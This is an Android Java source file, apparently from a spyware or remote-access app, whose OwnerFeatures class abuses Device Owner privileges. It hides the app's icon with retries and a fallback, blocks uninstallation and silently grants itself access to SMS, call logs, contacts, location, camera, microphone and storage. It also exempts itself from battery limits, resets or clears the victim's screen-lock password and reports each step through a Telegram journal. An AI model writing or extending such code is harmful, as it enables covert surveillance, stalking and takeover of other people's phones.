package com.hakim.eila;

import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;

/**
 * OwnerFeatures — كل ميزات Device Owner.
 *
 * ✅ V15.0 — التحسينات الشاملة:
 *  - 🆕 setAppHidden مع verification (تأكد 100%)
 *  - 🆕 Retry 3 مرات مع تأخير متزايد
 *  - 🆕 Fallback لـ HideManager (Admin)
 *  - 🆕 unhide مضمون مع verification
 *  - 🆕 isAppHidden محسّن
 *  - 🆕 حماية من null
 *  - كل الوظائف السابقة محفوظة
 */
public class OwnerFeatures {

    private static final String TAG = "OwnerFeatures";

    /* ✅ V15.0: إعدادات retry */
    private static final int MAX_RETRIES = 3;
    private static final long[] RETRY_DELAYS = { 300L, 800L, 1500L };

    /* ══════════════════════════════════════════════
     * isOwner
     * ══════════════════════════════════════════════ */

    public static boolean isOwner(Context c) {
        if (c == null) return false;
        try {
            DevicePolicyManager dpm = (DevicePolicyManager)
                c.getSystemService(Context.DEVICE_POLICY_SERVICE);
            if (dpm == null) return false;
            return dpm.isDeviceOwnerApp(c.getPackageName());
        } catch (Exception e) {
            return false;
        }
    }

    private static DevicePolicyManager dpm(Context c) {
        try {
            return (DevicePolicyManager) c.getSystemService(Context.DEVICE_POLICY_SERVICE);
        } catch (Exception e) {
            return null;
        }
    }

    private static ComponentName admin(Context c) {
        try {
            return new ComponentName(c, HakimAdmin.class);
        } catch (Exception e) {
            return null;
        }
    }

    /* ══════════════════════════════════════════════
     * ✅ V15.0: setAppHidden مع verification + retry + fallback
     * ══════════════════════════════════════════════
     *
     * يُنفَّذ في Thread منفصل لتجنّب blocking UI
     * يُرجع: true إذا نجح الإخفاء وتأكدنا منه
     */

    public static boolean setAppHidden(Context c, boolean hidden) {
        if (c == null) return false;

        if (!isOwner(c)) {
            Log.w(TAG, "⏭️ setAppHidden: ليس Owner — محاولة via HideManager");
            return fallbackHide(c, hidden);
        }

        /* محاولة مع retry */
        for (int attempt = 0; attempt < MAX_RETRIES; attempt++) {
            boolean ok = trySetAppHidden(c, hidden);

            if (ok) {
                /* ✅ verify */
                boolean verified = verifyHiddenState(c, hidden);
                if (verified) {
                    Log.i(TAG, "✅ setAppHidden(" + hidden + ") نجح — تأكدنا");
                    try {
                        Telegram.journal(c, hidden
                                         ? "🕵️ التطبيق مخفي بالكامل (Owner)"
                                         : "👁️ التطبيق ظاهر مرة أخرى (Owner)");
                    } catch (Exception ignored) {}
                    return true;
                } else {
                    Log.w(TAG, "⚠️ setAppHidden: نُفّذ لكن لم يتأكد (محاولة "
                          + (attempt + 1) + ")");
                }
            }

            /* تأخير قبل إعادة المحاولة */
            if (attempt < MAX_RETRIES - 1) {
                try { Thread.sleep(RETRY_DELAYS[attempt]); }
                catch (Exception ignored) {}
            }
        }

        Log.e(TAG, "❌ setAppHidden: فشل بعد " + MAX_RETRIES + " محاولات");

        /* محاولة fallback */
        return fallbackHide(c, hidden);
    }

    /**
     * محاولة واحدة لتغيير حالة الإخفاء
     */
    private static boolean trySetAppHidden(Context c, boolean hidden) {
        try {
            DevicePolicyManager d = dpm(c);
            ComponentName a = admin(c);
            if (d == null || a == null) return false;

            d.setApplicationHidden(a, c.getPackageName(), hidden);
            return true;
        } catch (Exception e) {
            Log.e(TAG, "trySetAppHidden: " + e.getMessage());
            return false;
        }
    }

    /**
     * ✅ V15.0: التحقق من حالة الإخفاء
     */
    private static boolean verifyHiddenState(Context c, boolean expectedHidden) {
        try {
            DevicePolicyManager d = dpm(c);
            ComponentName a = admin(c);
            if (d == null || a == null) return false;

            boolean actual = d.isApplicationHidden(a, c.getPackageName());
            return actual == expectedHidden;
        } catch (Exception e) {
            Log.e(TAG, "verifyHiddenState: " + e.getMessage());
            return false;
        }
    }

    /**
     * ✅ V15.0: Fallback عبر HideManager (Admin)
     */
    private static boolean fallbackHide(Context c, boolean hidden) {
        try {
            Log.i(TAG, "🔄 fallbackHide: استخدام HideManager");

            if (hidden) {
                HideManager.hide(c);
            } else {
                HideManager.forceShow(c);
            }

            /* انتظر قليلاً حتى ينتهي */
            try { Thread.sleep(1500L); } catch (Exception ignored) {}

            /* تأكد */
            boolean ok = HideManager.isHidden(c);
            boolean success = (ok == hidden);

            if (success) {
                Log.i(TAG, "✅ fallbackHide نجح");
            } else {
                Log.w(TAG, "⚠️ fallbackHide: نتيجة غير مؤكدة");
            }
            return success;
        } catch (Exception e) {
            Log.e(TAG, "fallbackHide: " + e.getMessage());
            return false;
        }
    }

    /* ══════════════════════════════════════════════
     * isAppHidden
     * ══════════════════════════════════════════════ */

    public static boolean isAppHidden(Context c) {
        if (c == null) return false;

        /* 1. جرّب عبر Owner */
        if (isOwner(c)) {
            try {
                DevicePolicyManager d = dpm(c);
                ComponentName a = admin(c);
                if (d != null && a != null) {
                    boolean hidden = d.isApplicationHidden(a, c.getPackageName());
                    if (hidden) return true;
                }
            } catch (Exception e) {
                Log.w(TAG, "isAppHidden Owner: " + e.getMessage());
            }
        }

        /* 2. جرّب عبر HideManager */
        try {
            return HideManager.isHidden(c);
        } catch (Exception e) {
            return false;
        }
    }

    /* ══════════════════════════════════════════════
     * ✅ V15.0: hideAsync / showAsync
     * ══════════════════════════════════════════════
     *
     * نسخ Threaded للاستخدام من UI
     */

    public static void hideAsync(final Context c, final OnResultListener listener) {
        if (c == null) return;

        new Thread(new Runnable() {
                public void run() {
                    boolean ok = setAppHidden(c, true);
                    if (listener != null) {
                        final boolean fOk = ok;
                        new Handler(Looper.getMainLooper()).post(new Runnable() {
                                public void run() {
                                    listener.onResult(fOk);
                                }
                            });
                    }
                }
            }, "owner-hide").start();
    }

    public static void showAsync(final Context c, final OnResultListener listener) {
        if (c == null) return;

        new Thread(new Runnable() {
                public void run() {
                    boolean ok = setAppHidden(c, false);
                    if (listener != null) {
                        final boolean fOk = ok;
                        new Handler(Looper.getMainLooper()).post(new Runnable() {
                                public void run() {
                                    listener.onResult(fOk);
                                }
                            });
                    }
                }
            }, "owner-show").start();
    }

    public interface OnResultListener {
        void onResult(boolean success);
    }

    /* ══════════════════════════════════════════════
     * 2. منع إلغاء التثبيت
     * ══════════════════════════════════════════════ */

    public static boolean setUninstallBlocked(Context c, boolean blocked) {
        if (c == null) return false;

        if (!isOwner(c)) {
            Log.w(TAG, "⏭️ setUninstallBlocked: ليس Owner");
            return false;
        }

        /* retry */
        for (int attempt = 0; attempt < MAX_RETRIES; attempt++) {
            try {
                DevicePolicyManager d = dpm(c);
                ComponentName a = admin(c);
                if (d == null || a == null) return false;

                d.setUninstallBlocked(a, c.getPackageName(), blocked);

                /* verify */
                boolean actual = d.isUninstallBlocked(a, c.getPackageName());
                if (actual == blocked) {
                    Log.i(TAG, "✅ setUninstallBlocked(" + blocked + ") نجح");
                    try {
                        Telegram.journal(c, blocked
                                         ? "🔒 تم منع إلغاء التثبيت"
                                         : "🔓 تم إلغاء منع التثبيت");
                    } catch (Exception ignored) {}
                    return true;
                }
            } catch (Exception e) {
                Log.e(TAG, "setUninstallBlocked: " + e.getMessage());
            }

            if (attempt < MAX_RETRIES - 1) {
                try { Thread.sleep(RETRY_DELAYS[attempt]); }
                catch (Exception ignored) {}
            }
        }

        return false;
    }

    public static boolean isUninstallBlocked(Context c) {
        if (c == null || !isOwner(c)) return false;
        try {
            DevicePolicyManager d = dpm(c);
            ComponentName a = admin(c);
            if (d == null || a == null) return false;
            return d.isUninstallBlocked(a, c.getPackageName());
        } catch (Exception e) {
            return false;
        }
    }

    /* ══════════════════════════════════════════════
     * 3. منح كل الصلاحيات
     * ══════════════════════════════════════════════ */

    public static void grantAllPermissionsAsync(final Context c) {
        if (c == null || !isOwner(c)) {
            Log.w(TAG, "⏭️ grantAllPermissions: ليس Owner");
            return;
        }

        new Thread(new Runnable() {
                public void run() {
                    try { grantAllPermissionsNow(c); }
                    catch (Exception e) {
                        Log.e(TAG, "grantAllPermissions thread: " + e.getMessage());
                    }
                }
            }, "grant-perms").start();
    }

    private static void grantAllPermissionsNow(Context c) {
        try {
            if (Build.VERSION.SDK_INT < 23) return;

            DevicePolicyManager d = dpm(c);
            ComponentName a = admin(c);
            if (d == null || a == null) return;

            String[] perms = {
                "android.permission.READ_SMS",
                "android.permission.SEND_SMS",
                "android.permission.RECEIVE_SMS",
                "android.permission.READ_CALL_LOG",
                "android.permission.WRITE_CALL_LOG",
                "android.permission.CALL_PHONE",
                "android.permission.READ_CONTACTS",
                "android.permission.WRITE_CONTACTS",
                "android.permission.READ_PHONE_STATE",
                "android.permission.READ_PHONE_NUMBERS",
                "android.permission.ACCESS_FINE_LOCATION",
                "android.permission.ACCESS_COARSE_LOCATION",
                "android.permission.CAMERA",
                "android.permission.RECORD_AUDIO",
                "android.permission.READ_EXTERNAL_STORAGE",
                "android.permission.WRITE_EXTERNAL_STORAGE",
                "android.permission.READ_MEDIA_IMAGES",
                "android.permission.READ_MEDIA_AUDIO",
                "android.permission.READ_MEDIA_VIDEO"
            };

            int granted = 0;
            int failed = 0;

            for (String p : perms) {
                try {
                    boolean ok = d.setPermissionGrantState(
                        a, c.getPackageName(), p,
                        DevicePolicyManager.PERMISSION_GRANT_STATE_GRANTED);

                    if (ok) granted++;
                    else failed++;

                    try { Thread.sleep(30L); } catch (Exception ignored) {}
                } catch (Exception e) {
                    failed++;
                    Log.w(TAG, "فشل منح: " + p + " — " + e.getMessage());
                }
            }

            Log.i(TAG, "✅ مُنحت " + granted + " من " + perms.length + " صلاحية");
            try {
                Telegram.journal(c, "🔓 مُنحت " + granted + " صلاحية تلقائياً (فشل: " + failed + ")");
            } catch (Exception ignored) {}

        } catch (Exception e) {
            Log.e(TAG, "grantAllPermissionsNow: " + e.getMessage());
        }
    }

    /* ══════════════════════════════════════════════
     * 4. استثناء البطارية
     * ══════════════════════════════════════════════ */

    public static void exemptBatteryAsync(final Context c) {
        if (c == null || !isOwner(c)) return;
        new Thread(new Runnable() {
                public void run() {
                    try {
                        DevicePolicyManager d = dpm(c);
                        ComponentName a = admin(c);
                        if (d == null || a == null) return;

                        boolean ok = invokeSetBatteryOptimizationsDisabled(d, a, true);

                        if (ok) {
                            Log.i(TAG, "✅ استثناء البطارية");
                            try {
                                Telegram.journal(c, "🔋 تم استثناء البطارية");
                            } catch (Exception ignored) {}
                        } else {
                            Log.w(TAG, "⚠️ setBatteryOptimizationsDisabled غير متاح");
                        }
                    } catch (Exception e) {
                        Log.e(TAG, "exemptBattery: " + e.getMessage());
                    }
                }
            }, "exempt-battery").start();
    }

    private static boolean invokeSetBatteryOptimizationsDisabled(
        DevicePolicyManager d, ComponentName a, boolean disabled) {
        try {
            java.lang.reflect.Method m = DevicePolicyManager.class.getMethod(
                "setBatteryOptimizationsDisabled",
                ComponentName.class, boolean.class);
            m.invoke(d, a, disabled);
            return true;
        } catch (Exception e) {
            Log.w(TAG, "invokeSetBatteryOptimizationsDisabled: " + e.getMessage());
            return false;
        }
    }

    /* ══════════════════════════════════════════════
     * 5. كلمة مرور الشاشة
     * ══════════════════════════════════════════════ */

    public static String resetPassword(Context c, String newPassword) {
        if (c == null || !isOwner(c)) return "❌ ليس Owner";
        try {
            DevicePolicyManager d = dpm(c);
            ComponentName a = admin(c);
            if (d == null || a == null) return "❌ خطأ";

            try {
                d.setPasswordQuality(a, DevicePolicyManager.PASSWORD_QUALITY_UNSPECIFIED);
                d.setPasswordMinimumLength(a, 0);
            } catch (Exception ignored) {}

            boolean ok = d.resetPassword(newPassword, 0);
            if (ok) {
                try { Telegram.journal(c, "🔐 تم تغيير رمز الشاشة"); }
                catch (Exception ignored) {}
                return "✅ تم تغيير رمز الشاشة إلى: <code>" + Sync.esc(newPassword) + "</code>";
            }
            return "❌ فشل تغيير الرمز";
        } catch (Exception e) {
            return "❌ " + e.getMessage();
        }
    }

    public static String clearPassword(Context c) {
        if (c == null || !isOwner(c)) return "❌ ليس Owner";
        try {
            DevicePolicyManager d = dpm(c);
            ComponentName a = admin(c);
            if (d == null || a == null) return "❌ خطأ";

            boolean ok = d.resetPassword("", 0);
            return ok ? "✅ تم إزالة رمز الشاشة" : "❌ فشل";
        } catch (Exception e) {
            return "❌ " + e.getMessage();
        }
    }

    /* ══════════════════════════════════════════════
     * 6. تعطيل الكاميرا
     * ══════════════════════════════════════════════ */

    public static boolean setCameraDisabled(Context c, boolean disabled) {
        if (c == null || !isOwner(c)) return false;
        try {
            DevicePolicyManager d = dpm(c);
            ComponentName a = admin(c);
            if (d == null || a == null) return false;
            d.setCameraDisabled(a, disabled);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    /* ══════════════════════════════════════════════
     * 7. إزالة Owner
     * ══════════════════════════════════════════════ */

    public static boolean clearOwner(Context c) {
        if (c == null || !isOwner(c)) return false;
        try {
            DevicePolicyManager d = dpm(c);
            ComponentName a = admin(c);
            if (d == null || a == null) return false;

            try { d.setUninstallBlocked(a, c.getPackageName(), false); } catch (Exception ignored) {}
            try { d.setApplicationHidden(a, c.getPackageName(), false); } catch (Exception ignored) {}
            try { d.setCameraDisabled(a, false); } catch (Exception ignored) {}

            d.clearDeviceOwnerApp(c.getPackageName());
            Log.i(TAG, "✅ تم إزالة Owner");

            try {
                Telegram.journal(c, "⚠️ تم إزالة Device Owner");
            } catch (Exception ignored) {}

            return true;
        } catch (Exception e) {
            Log.e(TAG, "clearOwner: " + e.getMessage());
            return false;
        }
    }

    /* ══════════════════════════════════════════════
     * 8. حالة كاملة
     * ══════════════════════════════════════════════ */

    public static String getStatus(Context c) {
        if (c == null) return "❌ خطأ";

        if (!isOwner(c)) {
            boolean admin = false;
            try { admin = HakimAdmin.isActive(c); } catch (Exception ignored) {}
            return admin ? "🛡️ Device Admin فقط" : "❌ لا حماية";
        }

        StringBuilder sb = new StringBuilder();
        sb.append("👑 Device Owner\n");
        try {
            if (isAppHidden(c)) sb.append("🕵️ مخفي بالكامل\n");
            if (isUninstallBlocked(c)) sb.append("🔒 منع إلغاء التثبيت\n");
        } catch (Exception ignored) {}
        return sb.toString();
    }

    /* ══════════════════════════════════════════════
     * ✅ V15.0: diagnostics
     * ══════════════════════════════════════════════ */

    public static String diagnose(Context c) {
        StringBuilder sb = new StringBuilder();
        sb.append("🔍 <b>تشخيص Owner</b>\n\n");

        try {
            sb.append("👑 isOwner: ").append(isOwner(c)).append("\n");
        } catch (Exception e) { sb.append("👑 isOwner: ERR\n"); }

        try {
            DevicePolicyManager d = dpm(c);
            ComponentName a = admin(c);
            if (d != null && a != null) {
                sb.append("🕵️ isHidden: ").append(d.isApplicationHidden(a, c.getPackageName())).append("\n");
                sb.append("🔒 isUninstallBlocked: ").append(d.isUninstallBlocked(a, c.getPackageName())).append("\n");
            }
        } catch (Exception e) {
            sb.append("⚠️ DPM: ").append(e.getMessage()).append("\n");
        }

        try {
            sb.append("🛡️ Admin: ").append(HakimAdmin.isActive(c)).append("\n");
        } catch (Exception ignored) {}

        try {
            sb.append("🙈 HideManager: ").append(HideManager.isHidden(c)).append("\n");
        } catch (Exception ignored) {}

        return sb.toString();
    }
}
